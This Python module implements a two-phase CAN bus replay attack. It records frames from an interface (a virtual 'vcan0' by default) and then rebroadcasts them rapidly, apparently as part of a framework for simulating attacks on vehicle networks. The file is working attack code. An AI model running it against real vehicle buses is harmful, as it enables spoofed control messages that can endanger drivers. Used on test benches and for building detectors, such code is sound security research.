"""Replay Attack - Record legitimate traffic and replay it."""
import time
import logging
from typing import List, Optional, Dict
from .base_attack import BaseAttack, AttackResult

logger = logging.getLogger(__name__)


class ReplayAttack(BaseAttack):
    """Record legitimate traffic, then replay it later.

    Two-phase attack:
    1. Capture phase: Record traffic from the bus
    2. Replay phase: Send captured frames at high speed
    """

    def __init__(self, interface: str = "vcan0",
                 target_ids: Optional[List[int]] = None,
                 capture_duration_s: float = 5.0):
        """Initialize replay attack.

        Args:
            interface: CAN interface name
            target_ids: List of CAN IDs to capture (None = all)
            capture_duration_s: Duration of capture phase
        """
        super().__init__(interface)
        self.target_ids = target_ids  # None = capture all
        self.capture_duration_s = capture_duration_s
        self.captured_messages: List[Dict] = []

    def capture(self) -> int:
        """Phase 1: Record legitimate traffic.

        Returns:
            Number of messages captured
        """
        self.captured_messages.clear()
        end_time = time.time() + self.capture_duration_s
        logger.info(f"Capturing traffic for {self.capture_duration_s}s...")

        while time.time() < end_time:
            msg = self._recv(timeout=0.1)
            if msg is None:
                continue
            if self.target_ids is None or \
               msg.arbitration_id in self.target_ids:
                self.captured_messages.append({
                    'id': msg.arbitration_id,
                    'data': bytes(msg.data),
                    'dlc': msg.dlc,
                    'timestamp': msg.timestamp
                })

        logger.info(f"Captured {len(self.captured_messages)} messages")
        return len(self.captured_messages)

    def execute(self, duration_s: float = 5.0) -> AttackResult:
        """Phase 2: Replay captured traffic.

        Args:
            duration_s: Duration of replay phase

        Returns:
            AttackResult with attack statistics
        """
        # Auto-capture if no messages stored
        if not self.captured_messages:
            captured = self.capture()
            if captured == 0:
                return AttackResult(
                    attack_type="replay",
                    start_time=time.time(),
                    end_time=time.time(),
                    frames_injected=0,
                    injected_ids=[],
                    description="No traffic captured for replay"
                )

        count = 0
        start = time.time()
        end_time = start + duration_s
        idx = 0
        msg_count = len(self.captured_messages)

        logger.info(f"Replaying {msg_count} captured messages...")

        while time.time() < end_time:
            msg_data = self.captured_messages[idx % msg_count]
            if self._send(msg_data['id'], msg_data['data']):
                count += 1
            idx += 1
            # Fast replay with minimal delay
            time.sleep(0.001)

        unique_ids = list(set(m['id'] for m in self.captured_messages))

        return AttackResult(
            attack_type="replay",
            start_time=start,
            end_time=time.time(),
            frames_injected=count,
            injected_ids=unique_ids[:20],
            description=f"Replayed {count} frames from "
                       f"{len(self.captured_messages)} captured, "
                       f"{len(unique_ids)} unique IDs"
        )
